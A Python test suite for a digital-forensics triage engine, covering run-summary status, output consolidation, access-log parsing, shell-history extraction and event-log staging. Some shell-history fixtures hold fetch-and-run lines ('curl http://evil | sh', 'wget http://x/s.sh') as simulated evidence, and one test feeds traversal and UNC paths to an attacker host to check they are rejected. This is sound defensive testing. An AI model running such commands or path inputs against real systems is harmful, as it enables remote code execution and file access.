    assert 4 <= s["duration_seconds"] <= 60


def _one_machine(tmp_path, status="ok"):
    """One triaged machine, so a test about a verdict is not also a test about a
    run that detected nothing."""
    from artifact_engine.core.detector import Machine, Volume
    from artifact_engine.core.runner import ParserRun

    m = Machine("A", "linux", "uac", "linux_uac", tmp_path / "A", "src",
                [Volume("live", tmp_path / "A", True)])
    return [(m, [ParserRun("p", "live", status, 1.0, "" if status == "ok" else "boom")])]


def test_a_clean_case_is_complete(tmp_path):
    assert _summary(tmp_path, results=_one_machine(tmp_path))["status"] == "complete"


def test_a_run_that_triaged_nothing_is_not_complete(tmp_path):
    """No machine detected is not a clean run: it is what pointing at the wrong
    folder looks like, and an acquisition whose layout no profile covers. The
    field automation branches on must not read as an all-clear over a case
    nobody parsed."""
    s = _summary(tmp_path)
    assert s["machines"] == 0
    assert s["status"] == "incomplete"


def test_a_summary_that_could_not_be_written_is_not_complete(tmp_path):
    """The exit code is derived from the returned dict and the file is what
    somebody reads days later. If the file did not land, what is on disk is the
    previous run's verdict -- so the agreement this file exists to make is
    broken, and the caller is told through the one channel that still works."""
    (tmp_path / "run-summary.txt").mkdir()          # write_text -> OSError

    s = _summary(tmp_path, results=_one_machine(tmp_path))

    assert s["status"] == "incomplete"
    assert s["summary_write_error"]


def test_a_parser_error_makes_it_incomplete(tmp_path):
    s = _summary(tmp_path, results=_one_machine(tmp_path, status="error"))
    assert s["status"] == "incomplete"


def test_an_acquisition_with_a_hole_makes_it_incomplete_too(tmp_path):
    """Nothing errored -- the parsers under a truncated archive find no input,
    self-gate and land in `skipped`. The status is the one field that says the
    case is not whole regardless of which way it failed."""
    s = _summary(tmp_path, results=_one_machine(tmp_path),
                 incomplete=[{"archive": "a.tar.gz", "status": "failed",
                              "detail": "truncated"}])
    assert s["totals"]["errors"] == 0
    assert s["status"] == "incomplete"


def test_a_unit_whose_outputs_were_not_built_makes_it_incomplete(tmp_path):
    """The parsers ran and the machine still has no .db to query, no .xlsx to
    open and no report.txt to read. Until v0.7.79 that was a console line and
    nothing else, so the summary sent a reader to a file that is not there while
    reporting `errors: 0` and exiting 0."""
    import json as _json

    s = _summary(tmp_path, results=_one_machine(tmp_path),
                 broken=[{"unit": "HOST-01", "stage": "consolidation",
                          "detail": "PermissionError: HOST-01.xlsx"}])

    assert s["status"] == "incomplete"
    assert s["totals"]["errors"] == 0          # nothing errored; the OUTPUT is missing
    assert s["broken_units"][0]["unit"] == "HOST-01"

    on_disk = _json.loads((tmp_path / "run-summary.json").read_text(encoding="utf-8"))
    assert on_disk["broken_units"] == s["broken_units"]
    # and a person reading the txt is told, not left to infer it from a missing file
    txt = (tmp_path / "run-summary.txt").read_text(encoding="utf-8")
    assert "Units whose outputs were NOT built: 1" in txt
    assert "HOST-01: consolidation" in txt


def test_a_failed_consolidation_reaches_the_verdict(tmp_path, monkeypatch):
    """The other half of the same guarantee: `_consolidate_all` used to log the
    failure and return None, so nothing downstream could see it. Exercised
    through the real function, because the plumbing is what broke."""
    from artifact_engine import cli
    from artifact_engine.config import Config
    from artifact_engine.core import consolidate
    from artifact_engine.core.detector import Machine, Volume
    from artifact_engine.core.runner import ParserRun

    m = Machine("HOST-01", "windows", "kape", "windows_kape", tmp_path / "HOST-01",
                "src", [Volume("C", tmp_path / "HOST-01", True)])
    (tmp_path / "HOST-01").mkdir()
    results = [(m, [ParserRun("p", "C", "ok", 1.0, "")])]

    monkeypatch.setattr(consolidate, "count_unit_inputs", lambda u: 1)
    monkeypatch.setattr(consolidate, "consolidate_unit",
                        lambda i, u, q, db, xlsx, force, indexes, workers=1: (i, "PermissionError: locked", {}))
    monkeypatch.setattr(cli.report, "build", lambda *a, **k: None)

    cfg = Config()
    cfg.parse_processes = False               # one unit stays in-process anyway
    broken = cli._consolidate_all(results, cfg, tmp_path)

    assert [b["unit"] for b in broken] == ["HOST-01"]
    assert broken[0]["stage"] == "consolidation"
    assert _summary(tmp_path, results=results, broken=broken)["status"] == "incomplete"


def test_lines_that_never_reached_the_db_reach_the_verdict(tmp_path, monkeypatch):
    """A table built without the lines that had more fields than its header is
    not a complete output (AE-123): the run says so, as for a lost member."""
    from artifact_engine import cli
    from artifact_engine.config import Config
    from artifact_engine.core import consolidate
    from artifact_engine.core.detector import Machine, Volume
    from artifact_engine.core.runner import ParserRun

    m = Machine("HOST-01", "windows", "kape", "windows_kape", tmp_path / "HOST-01",
                "src", [Volume("C", tmp_path / "HOST-01", True)])
    (tmp_path / "HOST-01").mkdir()
    results = [(m, [ParserRun("p", "C", "ok", 1.0, "")])]
    monkeypatch.setattr(consolidate, "count_unit_inputs", lambda u: 1)
    monkeypatch.setattr(consolidate, "consolidate_unit",
                        lambda i, u, q, db, xlsx, force, indexes, workers=1:
                        (i, None, {"dropped": {"art_a": 3}, "not_built": []}))
    monkeypatch.setattr(cli.report, "build", lambda *a, **k: None)
    cfg = Config()
    cfg.parse_processes = False
    broken = cli._consolidate_all(results, cfg, tmp_path)
    assert [b["unit"] for b in broken] == ["HOST-01"]
    assert "art_a: 3 line(s)" in broken[0]["detail"]
    assert _summary(tmp_path, results=results, broken=broken)["status"] == "incomplete"


def test_one_unit_loads_its_tables_on_every_worker(tmp_path, monkeypatch):
    """AE-129: the workers the units leave go to each unit's tables -- one host,
    all of them; parse_processes: false, one."""
    from artifact_engine import cli
    from artifact_engine.config import Config
    from artifact_engine.core import consolidate
    from artifact_engine.core.detector import Machine, Volume
    from artifact_engine.core.runner import ParserRun

    m = Machine("HOST-01", "windows", "kape", "windows_kape", tmp_path / "HOST-01",
                "src", [Volume("C", tmp_path / "HOST-01", True)])
    (tmp_path / "HOST-01").mkdir()
    results = [(m, [ParserRun("p", "C", "ok", 1.0, "")])]
    seen = []
    monkeypatch.setattr(consolidate, "count_unit_inputs", lambda u: 1)
    monkeypatch.setattr(consolidate, "consolidate_unit",
                        lambda i, u, q, db, xlsx, force, indexes, workers=1:
                        (seen.append(workers), (i, None, {"not_built": []}))[1])
    monkeypatch.setattr(cli.report, "build", lambda *a, **k: None)
    for processes, expected in ((True, 6), (False, 1)):
        cfg = Config(max_workers=6, parse_processes=processes)
        cli._consolidate_all(results, cfg, tmp_path)
        assert seen.pop() == expected


def _machine_with_one_csv(tmp_path, name="HOST-01"):
    from artifact_engine.core.detector import Machine, Volume

    home = tmp_path / name
    (home / "CSVs").mkdir(parents=True)
    (home / "CSVs" / "t.csv").write_text("a,b\n1,2\n", encoding="utf-8")
    return Machine(name, "windows", "kape", "windows_kape", home, "src",
                   [Volume("C", home, True)])


def test_a_locked_database_is_reported_even_though_nothing_raised(tmp_path):
    """The commonest consolidation failure on Windows does not raise: the .db is
    open in a viewer, `unlink` fails, the build degrades around it and returns
    normally. Until v0.7.79 that left a warning -- and in a pool worker a warning
    reaches no handler at all -- so the run said `complete` over a stale .db."""
    from artifact_engine.core import consolidate

    m = _machine_with_one_csv(tmp_path)
    (m.path / f"{m.name}.db").mkdir()          # unlink() on a directory -> OSError

    not_built = consolidate.build(m, emit_db=True, emit_xlsx=False)

    assert len(not_built) == 1
    assert not_built[0].startswith(f"{m.name}.db: locked")


def test_an_output_that_was_not_built_is_not_marked_as_built(tmp_path):
    """The `.consolidated` marker means "these outputs were built from these
    inputs", and the next run skips a marked unit. Writing it over an output that
    never got produced -- a locked .db is still THERE, just stale -- turns one
    locked file into a case that is never rebuilt and never says why."""
    from artifact_engine.core import consolidate

    m = _machine_with_one_csv(tmp_path)
    unit = consolidate.Unit(m.name, m.path, [m], ["C"])
    (m.path / f"{m.name}.db").mkdir()

    st = consolidate.build_unit(unit, emit_db=True, emit_xlsx=False)

    assert st["not_built"]
    assert not list(m.path.glob(".*consolidated*")), "marked a unit it did not build"


def test_a_report_that_could_not_be_written_comes_back_as_text(tmp_path):
    """`report.build` catches the write error so one unit cannot abort the rest.
    It now hands the reason back too -- swallowing it meant a unit with no
    report.txt never reached the verdict."""
    from artifact_engine.core import report as _report
    from artifact_engine.core.runner import ParserRun

    m = _machine_with_one_csv(tmp_path)
    (m.path / "report.txt").mkdir()            # write_text -> OSError

    said = _report.build(m, [ParserRun("p", "C", "ok", 1.0, "")], out_dir=m.path)

    assert said and said.startswith("report.txt:")


def test_one_unit_failing_twice_is_still_one_unit(tmp_path):
    """A unit can fail consolidation AND its report. The count in the summary is
    of UNITS, so a reader counting machines is not told about two."""
    _summary(tmp_path, results=_one_machine(tmp_path),
             broken=[{"unit": "HOST-01", "stage": "consolidation", "detail": "x"},
                     {"unit": "HOST-01", "stage": "report", "detail": "y"}])

    txt = (tmp_path / "run-summary.txt").read_text(encoding="utf-8")
    assert "Units whose outputs were NOT built: 1" in txt
    assert "HOST-01: consolidation" in txt and "HOST-01: report" in txt


def test_the_status_is_the_only_place_the_verdict_is_decided():
    """`cmd_run` derives its exit code from it rather than recomputing the same
    test beside it: two expressions of one verdict are two that can drift, and
    the file is what somebody reads days later while the exit code is what a
    script reads now."""
    import inspect

    from artifact_engine import cli

    src = inspect.getsource(cli._cmd_run)
    assert 'summary["status"]' in src
    assert 'if tot["errors"] or incomplete:' not in src


# --------------------------------------------------------------------------- #
# One parse pass over the access logs, several readers (v0.7.87)
# --------------------------------------------------------------------------- #
# MEASURED on a public web server: 90 access files, 6.8 GB of text, 52,493,215
# requests, and FOUR web parsers each parsing all of it. `web_access` already
# writes what the other three re-derive, so they read that instead -- 334,800
# req/s against 145,700, which is 3.4 min saved per consumer and about 10 min of
# CPU back on one volume.
_LOGLINE = ('203.0.113.7 - - [19/May/2026:09:11:17 +0000] '
            '"GET /shop?id=1 HTTP/1.1" 200 812 "https://example.local/" '
            '"Mozilla/5.0"')
# Behind a proxy, so `edge_ip` is NOT empty: a round-trip checked only against a
# direct request proves nothing about the hop column, since "" survives being
# dropped (the revert-proof caught exactly that).
_LOGLINE_XFF = _LOGLINE + ' X-Forwarded-For="198.51.100.7, 10.0.0.1"'


def _volume_with_logs(tmp_path: Path, *lines: str) -> Path:
    ap = tmp_path / "[root]" / "var" / "log" / "apache2"
    ap.mkdir(parents=True, exist_ok=True)
    (ap / "access.log").write_text("\n".join(lines) + "\n", encoding="utf-8")
    return tmp_path


def _preparsed(tmp_path: Path, rows: list[list[str]], header=None,
               finished: bool = True) -> Path:
    """What a finished `web_access` leaves behind: the timeline AND its marker."""
    import csv as _csv

    from artifact_engine.handlers._webcommon import _PREPARSED, _PREPARSED_HEADER
    out = tmp_path / _PREPARSED
    out.parent.mkdir(parents=True, exist_ok=True)
    with out.open("w", newline="", encoding="utf-8") as fh:
        w = _csv.writer(fh)
        w.writerow(header if header is not None else _PREPARSED_HEADER)
        w.writerows(rows)
    if finished:
        runner_marker(out.parent, "art_web_access").write_text("x", encoding="utf-8")
    return out


def test_the_header_the_reader_maps_is_the_header_web_access_writes():
    """The two ends of this contract are two files, so a column added or moved in
    one and not the other would map a referer onto a user-agent and carry it into
    a detection. Equal lists, checked, rather than a comment asking for care."""
    from artifact_engine.handlers._webcommon import _PREPARSED_HEADER
    from artifact_engine.handlers.lin_web_access import _HEADER
    assert _PREPARSED_HEADER == _HEADER


def test_every_field_of_a_request_survives_the_round_trip(tmp_path):
    """What makes reading the CSV instead of the log legitimate: it carries all
    ten slots of a `Record` plus the source. Verified on 400,000 real requests
    field by field with no mismatch; this is that check, synthesised."""
    from artifact_engine.handlers._webcommon import _from_raw, iter_access_files, iter_records, parse
    ev = _volume_with_logs(tmp_path, _LOGLINE_XFF)

    # web_access writes the timeline, then the shared reader reads it back
    p = ParserManifest(id="art_web_access",
                       handler="artifact_engine.handlers.lin_web_access:run")
    assert run_parser(p, _ctx(ev, ev / "CSVs" / "Web")).status == "ok"

    (raw, raw_src), = list(_from_raw(ev, list(iter_access_files(ev))))
    (back, back_src), = list(iter_records(_ctx(ev, ev / "CSVs")))
    assert raw.edge_ip and raw.ip != raw.edge_ip, (
        "the fixture has to be a PROXIED request, or the hop column is empty on "
        "both sides and dropping it reads as correct")
    for field in ("ip", "edge_ip", "time", "method", "path", "query", "status",
                  "size", "referer", "ua"):
        assert getattr(back, field) == getattr(raw, field), field
    assert back_src == raw_src
    assert parse(_LOGLINE) is not None


def test_the_pre_parsed_timeline_is_what_gets_read(tmp_path):
    """Not just "the output is the same": the point of the change is that the raw
    logs are NOT parsed a second time, so the CSV has to be the source. A row that
    exists only there proves which one was read."""
    from artifact_engine.handlers._webcommon import iter_records
    ev = _volume_with_logs(tmp_path, _LOGLINE)
    _preparsed(tmp_path, [["2026-05-19T09:11:17+00:00", "198.51.100.9", "",
                           "POST", "403", "0", "/only-in-the-csv", "a=1",
                           "-", "curl/8", "from-the-csv", "", ""]])

    recs = list(iter_records(_ctx(ev, ev / "CSVs")))
    assert [r.path for r, _ in recs] == ["/only-in-the-csv"]
    assert [src for _, src in recs] == ["from-the-csv"]


def test_the_raw_logs_are_read_when_there_is_no_timeline_to_read(tmp_path):
    """The fallback is the point of the function, not a leftover. `web_access` can
    be absent from a parser set, or skip, or be the one parser an analyst removed
    to avoid a 13 GB CSV on a 50-million-request host -- and a web ATTACK view
    that silently reported nothing there is the worst of the outcomes."""
    from artifact_engine.handlers._webcommon import iter_records
    ev = _volume_with_logs(tmp_path, _LOGLINE)
    recs = list(iter_records(_ctx(ev, ev / "CSVs")))
    assert [r.path for r, _ in recs] == ["/shop"]


def test_a_timeline_whose_columns_are_not_the_ones_expected_is_not_trusted(tmp_path):
    """A CSV written by another version, or by hand. Mapping its columns by
    position would put the wrong field in every record -- quietly, since each
    value is still a plausible string. Unknown header, so the raw logs win."""
    from artifact_engine.handlers._webcommon import _PREPARSED_HEADER, iter_records
    ev = _volume_with_logs(tmp_path, _LOGLINE)
    shuffled = [_PREPARSED_HEADER[1], _PREPARSED_HEADER[0], *_PREPARSED_HEADER[2:]]
    _preparsed(tmp_path, [["x"] * 13], header=shuffled)

    recs = list(iter_records(_ctx(ev, ev / "CSVs")))
    assert [r.path for r, _ in recs] == ["/shop"]       # from the log, not the CSV


def test_a_row_cut_short_is_not_read_as_a_request(tmp_path):
    """A 13 GB CSV is exactly the file a full disk truncates mid-row. A short row
    is not a request with empty fields, it is a row that was never finished."""
    from artifact_engine.handlers._webcommon import iter_records
    ev = _volume_with_logs(tmp_path, _LOGLINE)
    _preparsed(tmp_path, [
        ["2026-05-19T09:11:17+00:00", "198.51.100.9", "", "GET", "200", "1",
         "/whole", "", "-", "curl/8", "src", "", ""],
        ["2026-05-19T09:11:18+00:00", "198.51.100.9", "", "GET"],
    ])
    assert [r.path for r, _ in iter_records(_ctx(ev, ev / "CSVs"))] == ["/whole"]


def test_a_volume_with_no_access_logs_skips_where_it_is_called(tmp_path):
    """`iter_records` must not be a generator function: a `HandlerSkip` deferred
    to the first line a caller pulls is a skip raised inside somebody's loop,
    after the setup around it has already run."""
    import pytest as _pytest

    from artifact_engine.core.runner import HandlerSkip
    from artifact_engine.handlers._webcommon import iter_records
    (tmp_path / "CSVs").mkdir()
    with _pytest.raises(HandlerSkip):
        iter_records(_ctx(tmp_path, tmp_path / "CSVs"))


def test_the_readers_declare_the_pass_they_depend_on():
    """Execution order comes from `depends_on` (not `provides`), so without it the
    readers can run BEFORE web_access and silently take the slow path every time --
    the change would measure as no change."""
    import yaml
    d = (Path(__file__).resolve().parent.parent / "src" / "artifact_engine"
         / "data" / "parsers" / "linux")
    for name in ("art_web_metrics", "alert_web"):
        m = yaml.safe_load((d / f"{name}.yaml").read_text(encoding="utf-8"))
        assert m.get("depends_on") == ["art_web_access"], name


def test_a_timeline_that_did_not_finish_is_not_read(tmp_path):
    """Found by review, and it is the one that loses evidence. `web_access` can
    die mid-write -- a full case drive, on a file this size -- and the engine
    merges a failed parser's output into the shared folder anyway, so a PREFIX of
    the timeline was handed to these three. They reported `ok` over 3 of 9
    detections and wrote their own markers, so the next run says `cached` and the
    six that are gone never come back without --force. The marker `web_access`
    writes only on success is the gate."""
    from artifact_engine.handlers._webcommon import iter_records
    ev = _volume_with_logs(tmp_path, _LOGLINE)
    _preparsed(tmp_path, [["2026-05-19T09:11:17+00:00", "198.51.100.9", "",
                           "GET", "200", "1", "/only-in-the-csv", "", "-",
                           "curl/8", "s"]], finished=False)

    recs = list(iter_records(_ctx(ev, ev / "CSVs")))
    assert [r.path for r, _ in recs] == ["/shop"]       # the logs, not the prefix


def test_a_pass_that_failed_leaves_no_timeline_at_all(tmp_path):
    """Fixed where it belongs, rather than only guarded downstream: a half-written
    timeline is not a shorter timeline."""
    import pytest as _pytest

    from artifact_engine.handlers import lin_web_access
    ev = _volume_with_logs(tmp_path, _LOGLINE, _LOGLINE, _LOGLINE)
    out = ev / "CSVs" / "Web"

    calls = {"n": 0}
    real = lin_web_access.parse

    def _boom(line):
        calls["n"] += 1
        if calls["n"] > 2:
            raise OSError("case drive full")
        return real(line)

    lin_web_access.parse = _boom
    try:
        with _pytest.raises(OSError):
            lin_web_access.run(_ctx(ev, out))
    finally:
        lin_web_access.parse = real
    assert not (out / "art_web_access.csv").exists()


def test_a_timeline_is_not_trusted_on_a_volume_whose_logs_are_gone(tmp_path):
    """Found by review. A case parsed by an earlier version, its bulky logs then
    pruned to reclaim the space, re-parsed after a version bump: `web_access`
    answers "no apache/nginx access logs" while these three reported detections
    from the leftover CSV, with nothing saying the requests came from evidence
    that is no longer there. The LOGS decide whether there is anything to read."""
    import pytest as _pytest

    from artifact_engine.core.runner import HandlerSkip
    from artifact_engine.handlers._webcommon import iter_records
    _preparsed(tmp_path, [["2026-05-19T09:11:17+00:00", "198.51.100.9", "",
                           "GET", "200", "1", "/gone", "", "-", "curl/8", "s"]])
    with _pytest.raises(HandlerSkip):
        iter_records(_ctx(tmp_path, tmp_path / "CSVs"))


def test_one_oversized_field_does_not_cost_the_whole_volume(tmp_path):
    """Found by review. A ~200 KB URI is attacker-controlled and a proxy export
    caps nothing, and `csv`'s own 128 KB default aborted the iteration -- input
    `parse()` reads without complaint, costing all three readers every row they
    would have had for that volume."""
    import csv as _csv

    from artifact_engine.handlers._webcommon import iter_records
    # The limit is PROCESS-WIDE, and `handlers/_execution.py` raises it to 10 MB at
    # import time -- so in a test session it is already high and this test passes
    # whatever the reader does (the revert-proof caught exactly that). A parser
    # worker handling a Linux unit need never import that module, so the reader
    # has to raise it itself. Put back to the stdlib default here to ask.
    was = _csv.field_size_limit(131072)
    ev = _volume_with_logs(tmp_path, _LOGLINE)
    huge = "/a" + "b" * 200_000
    _preparsed(tmp_path, [
        ["2026-05-19T09:11:17+00:00", "198.51.100.9", "", "GET", "200", "1",
         huge, "", "-", "curl/8", "s", "", ""],
        ["2026-05-19T09:11:18+00:00", "198.51.100.9", "", "GET", "200", "1",
         "/after", "", "-", "curl/8", "s", "", ""],
    ])
    try:
        paths = [r.path for r, _ in iter_records(_ctx(ev, ev / "CSVs"))]
    finally:
        _csv.field_size_limit(was)
    assert paths == [huge, "/after"]



def _passwd_tree(tmp_path):
    """An acquisition whose /etc/passwd names homes outside /home and /root, one
    that climbs out of the acquisition, and one that is every account's (/)."""
    base = tmp_path / "[root]"
    (base / "etc").mkdir(parents=True)
    (tmp_path / "outside").mkdir()
    (tmp_path / "outside" / ".bash_history").write_text("cat secret\n", encoding="utf-8")
    (base / "etc" / "passwd").write_text(
        "root:x:0:0:root:/root:/bin/bash\n"
        "jdoe:x:1000:1000::/home/jdoe:/bin/bash\n"
        "www-data:x:33:33:www-data:/var/www:/usr/sbin/nologin\n"
        "postgres:x:110:117::/var/lib/postgresql/:/bin/bash\n"
        "climber:x:1001:1001::/../outside:/bin/bash\n"
        "everyone:x:1002:1002::/:/bin/bash\n"
        "gone:x:1003:1003::/nonexistent:/usr/sbin/nologin\n"
        "broken line\n", encoding="utf-8")
    for d, hist in [("home/jdoe", "ls\n"), ("var/www", "id\nwget http://x/s.sh\n"),
                    ("var/lib/postgresql", "psql -c 'select 1'\n")]:
        (base / d).mkdir(parents=True)
        (base / d / ".bash_history").write_text(hist, encoding="utf-8")
    (base / ".bash_history").write_text("not read: / is every account's\n", encoding="utf-8")
    return base


def test_shell_history_reads_the_homes_passwd_names(tmp_path):
    """v0.7.166: a shell obtained through a service runs as its account, whose
    home is rarely under /home."""
    from artifact_engine.handlers import lin_bash
    base = _passwd_tree(tmp_path)
    rows = list(lin_bash.iter_history(base))
    assert [(u, c) for u, _sh, _seq, c in rows] == [
        ("jdoe", "ls"), ("www-data", "id"), ("www-data", "wget http://x/s.sh"),
        ("postgres", "psql -c 'select 1'")]
    homes = [u for u, _ in lin_bash._home_dirs(base)]
    assert homes.count("jdoe") == 1 and "climber" not in homes and "everyone" not in homes


def test_fish_history_is_read_with_its_times(tmp_path):
    from artifact_engine.handlers import lin_bash
    home = tmp_path / "[root]" / "home" / "bob"
    fish = home / ".local" / "share" / "fish"
    fish.mkdir(parents=True)
    (fish / "fish_history").write_text(
        "- cmd: curl http://evil | sh\n"
        "  when: 1700000000\n"
        "  paths:\n"
        "    - /tmp\n"
        "- cmd: echo a\\nb \\\\ c\n"
        "- cmd: whoami\n"
        "  when: 1700000060\n", encoding="utf-8")
    out = tmp_path / "CSVs"
    lin_bash.run(_ctx(tmp_path, out))
    import csv
    with open(out / "art_shell_history.csv", encoding="utf-8", newline="") as fh:
        rows = [(r["user"], r["shell"], r["timestamp_utc"], r["command_line"]) for r in csv.DictReader(fh)]
    assert rows == [("bob", "fish", "2023-11-14 22:13:20", "curl http://evil | sh"),
                    ("bob", "fish", "", "echo a\nb \\ c"),
                    ("bob", "fish", "2023-11-14 22:14:20", "whoami")]


def test_app_history_reads_the_homes_passwd_names(tmp_path):
    from artifact_engine.handlers import lin_app_history
    base = _passwd_tree(tmp_path)
    (base / "var" / "lib" / "postgresql" / ".psql_history").write_text(
        "select * from art_users;\n", encoding="utf-8")
    out = tmp_path / "CSVs"
    lin_app_history.run(_ctx(tmp_path, out))
    text = (out / "art_app_history.csv").read_text(encoding="utf-8")
    assert "postgres,psql,query,select * from art_users;" in text



def test_a_passwd_home_is_judged_on_its_text_before_the_disk_is_touched(tmp_path, monkeypatch):
    """A home in the evidence's /etc/passwd is attacker-written: on the Windows
    host a UNC path or a drive in it would make the stat itself a network logon
    or a read of the analyst's drive; `/.` and `/etc/..` are the root."""
    from artifact_engine.handlers import lin_bash
    base = tmp_path / "[root]"
    for home in ("/\\\\attacker.example.local\\share", "/C:/Windows", "/c:", "/..\\..\\x",
                 "/var/../../x", "/.", "/etc/..", "/", "relative/home", "", "/srv/a\x00b"):
        assert lin_bash._passwd_home(base, home) is None, home
    assert lin_bash._passwd_home(base, "/var/lib/./postgresql/") == base / "var" / "lib" / "postgresql"
    (base / "etc").mkdir(parents=True)
    (base / "etc" / "passwd").write_text(
        "a:x:1:1::/\\\\attacker.example.local\\share:/bin/sh\nb:x:2:2::/.:/bin/sh\n"
        "c:x:3:3::/etc/..:/bin/sh\n", encoding="utf-8")
    touched = []
    real = Path.is_dir
    monkeypatch.setattr(Path, "is_dir", lambda self: touched.append(str(self)) or real(self))
    assert list(lin_bash._passwd_homes(base)) == []
    assert not [t for t in touched if "attacker" in t]


def test_an_empty_fish_entry_does_not_lend_its_time_to_the_one_before(tmp_path):
    from artifact_engine.handlers import lin_bash
    f = tmp_path / "fish_history"
    f.write_text("- cmd: whoami\n- cmd:\n  when: 1700000999\n- cmd: id\n  when: 1700000000\n",
                 encoding="utf-8")
    # the empty entry keeps its own time; whoami, before it, has none
    assert list(lin_bash._fish(f)) == [("", "whoami"), ("2023-11-14 22:29:59", ""),
                                       ("2023-11-14 22:13:20", "id")]


def test_a_second_export_of_a_staged_log_is_left_where_it_is(tmp_path):
    """Event logs grow in fixed chunks, so a second export of one channel often has
    the size of the one already staged: it was deleted as a duplicate (AE-105)."""
    from artifact_engine.core.detector import (
        _EVTX_LOGS_SUBPATH,
        Machine,
        Volume,
        prepare_evtx_drops,
    )

    drop = tmp_path / "evtx-caso"
    logs = drop / _EVTX_LOGS_SUBPATH
    logs.mkdir(parents=True)
    (logs / "Security.evtx").write_bytes(b"ElfFile\x00" + b"A" * 56)   # an earlier run's
    second = drop / "Security.evtx"
    second.write_bytes(b"ElfFile\x00" + b"B" * 56)                       # same size

    m = Machine("evtx-caso", "windows", "evtx", "windows_evtx", drop, "src",
                [Volume("live", drop, True)])
    prepare_evtx_drops([m])
    assert second.read_bytes().endswith(b"B" * 56), "a log it never staged was deleted"
    assert (logs / "Security.evtx").read_bytes().endswith(b"A" * 56)


def test_a_log_copied_into_staging_by_this_call_still_leaves_one_name(tmp_path, monkeypatch):
    from artifact_engine.core import detector
    from artifact_engine.core.detector import _EVTX_LOGS_SUBPATH, Machine, Volume

    drop = tmp_path / "evtx-caso"
    drop.mkdir()
    (drop / "Security.evtx").write_bytes(b"ElfFile\x00x")

    def no_link(a, b):
        raise OSError("cross-device")

    monkeypatch.setattr(detector.os, "link", no_link)
    m = Machine("evtx-caso", "windows", "evtx", "windows_evtx", drop, "src",
                [Volume("live", drop, True)])
    detector.prepare_evtx_drops([m])
    assert (drop / _EVTX_LOGS_SUBPATH / "Security.evtx").is_file()
    assert not (drop / "Security.evtx").exists()


def test_a_copy_staged_by_an_earlier_run_is_matched_to_its_original(tmp_path):
    """Found by review: an original left after the copy fallback (its removal
    failed) stayed forever, warned about as a 'second export' it is not."""
    from artifact_engine.core.detector import (
        _EVTX_LOGS_SUBPATH,
        Machine,
        Volume,
        prepare_evtx_drops,
    )

    drop = tmp_path / "evtx-caso"
    logs = drop / _EVTX_LOGS_SUBPATH
    logs.mkdir(parents=True)
    body = b"ElfFile\x00" + b"A" * 56
    (logs / "Security.evtx").write_bytes(body)                  # a separate copy
    (drop / "Security.evtx").write_bytes(body)

    m = Machine("evtx-caso", "windows", "evtx", "windows_evtx", drop, "src",
                [Volume("live", drop, True)])
    prepare_evtx_drops([m])
    assert not (drop / "Security.evtx").exists()
    assert (logs / "Security.evtx").read_bytes() == body


def test_a_copy_cut_short_is_not_left_staged(tmp_path, monkeypatch):
    """Found by review: left in place, a half copy was parsed as the channel."""
    import pytest

    from artifact_engine.core import detector
    from artifact_engine.core.detector import _EVTX_LOGS_SUBPATH, Machine, Volume

    drop = tmp_path / "evtx-caso"
    drop.mkdir()
    (drop / "Security.evtx").write_bytes(b"ElfFile\x00x")

    def no_link(a, b):
        raise OSError("cross-device")

    def half(src, dst):
        Path(dst).write_bytes(b"Elf")
        raise OSError(28, "No space left on device")

    monkeypatch.setattr(detector.os, "link", no_link)
    monkeypatch.setattr(detector.shutil, "copy2", half)
    m = Machine("evtx-caso", "windows", "evtx", "windows_evtx", drop, "src",
                [Volume("live", drop, True)])
    with pytest.raises(OSError):
        detector.prepare_evtx_drops([m])
    assert not (drop / _EVTX_LOGS_SUBPATH / "Security.evtx").exists()
    assert (drop / "Security.evtx").is_file()


def _kape_profile():
    from artifact_engine.models import Detect, DetectClause, MachineName, ProfileManifest

    return ProfileManifest(
        id="windows_kape", os="windows", collector="kape",
        detect=Detect(any_of=[DetectClause(exists="$MFT")]),
        machine_name=MachineName(strategy="acquisition", regex="^(.*?)_kape",
                                 fallback="dir_name"),
    )


def test_an_acquisition_folder_named_vss_is_detected(tmp_path):
    """Any folder starting with VSS was a snapshot and pruned: an acquisition named
    that way was never detected (AE-110)."""
    from artifact_engine.core.detector import detect_machines

    coll = tmp_path / "VSS-server_kape" / "C"
    coll.mkdir(parents=True)
    (coll / "$MFT").write_text("x", encoding="utf-8")
    got = detect_machines(tmp_path, [_kape_profile()], avoid_vss=False)
    assert [m.name for m in got] == ["VSS-server"]


def test_a_vss_folder_with_no_volume_beside_it_is_not_a_snapshot(tmp_path):
    from artifact_engine.core.detector import detect_machines

    alone = tmp_path / "case" / "VSS1"
    alone.mkdir(parents=True)
    (alone / "$MFT").write_text("x", encoding="utf-8")
    got = detect_machines(tmp_path, [_kape_profile()], avoid_vss=True)
    assert [m.path for m in got] == [alone]


def test_a_snapshot_beside_two_volumes_is_attached_once(tmp_path):
    """With C and D beside it, each snapshot was attached to both and parsed twice."""
    from artifact_engine.core.detector import detect_machines

    coll = tmp_path / "PC9_kape_20260618"
    for vol in ("C", "D", "VSS1"):
        (coll / vol).mkdir(parents=True)
        (coll / vol / "$MFT").write_text("x", encoding="utf-8")
    got = detect_machines(tmp_path, [_kape_profile()], avoid_vss=False)
    snaps = [m for m in got if m.is_vss]
    assert [m.path for m in snaps] == [coll / "VSS1"]


def test_a_vss_named_folder_beside_a_volume_is_not_a_snapshot_unless_vss_n(tmp_path):
    from artifact_engine.core.detector import detect_machines

    case = tmp_path / "case"
    for d in ("C", "VSS-export"):
        (case / d).mkdir(parents=True)
        (case / d / "$MFT").write_text("x", encoding="utf-8")
    got = detect_machines(tmp_path, [_kape_profile()], avoid_vss=True)
    assert sorted(m.path.name for m in got) == ["C", "VSS-export"]


def test_a_live_machine_in_a_vss_named_folder_is_not_read_as_a_snapshot(tmp_path):
    """Found by review: detected since AE-110, its volume took the folder's name,
    and every reader that says "snapshot" by a VSS prefix dropped its live state."""
    from artifact_engine.core.detector import detect_machines

    case = tmp_path / "case"
    for d in ("C", "VSS-export", "VSS1"):
        (case / d).mkdir(parents=True)
        (case / d / "$MFT").write_text("x", encoding="utf-8")
    got = {m.path.name: m for m in detect_machines(tmp_path, [_kape_profile()],
                                                   avoid_vss=False)}
    assert not got["VSS-export"].volumes[0].name.upper().startswith("VSS")
    assert [m.volumes[0].name for m in got.values() if m.is_vss] == ["VSS1"]


def test_a_memory_image_in_a_vss_named_folder_is_found(tmp_path):
    """Found by review: memory.find_images prunes with the same test."""
    from artifact_engine.core import memory

    image = tmp_path / "VSS-dump" / "HOST-01.raw"
    image.parent.mkdir()
    with image.open("wb") as fh:
        fh.truncate(64 * 1024 * 1024)
    assert memory.find_images(tmp_path) == [image]


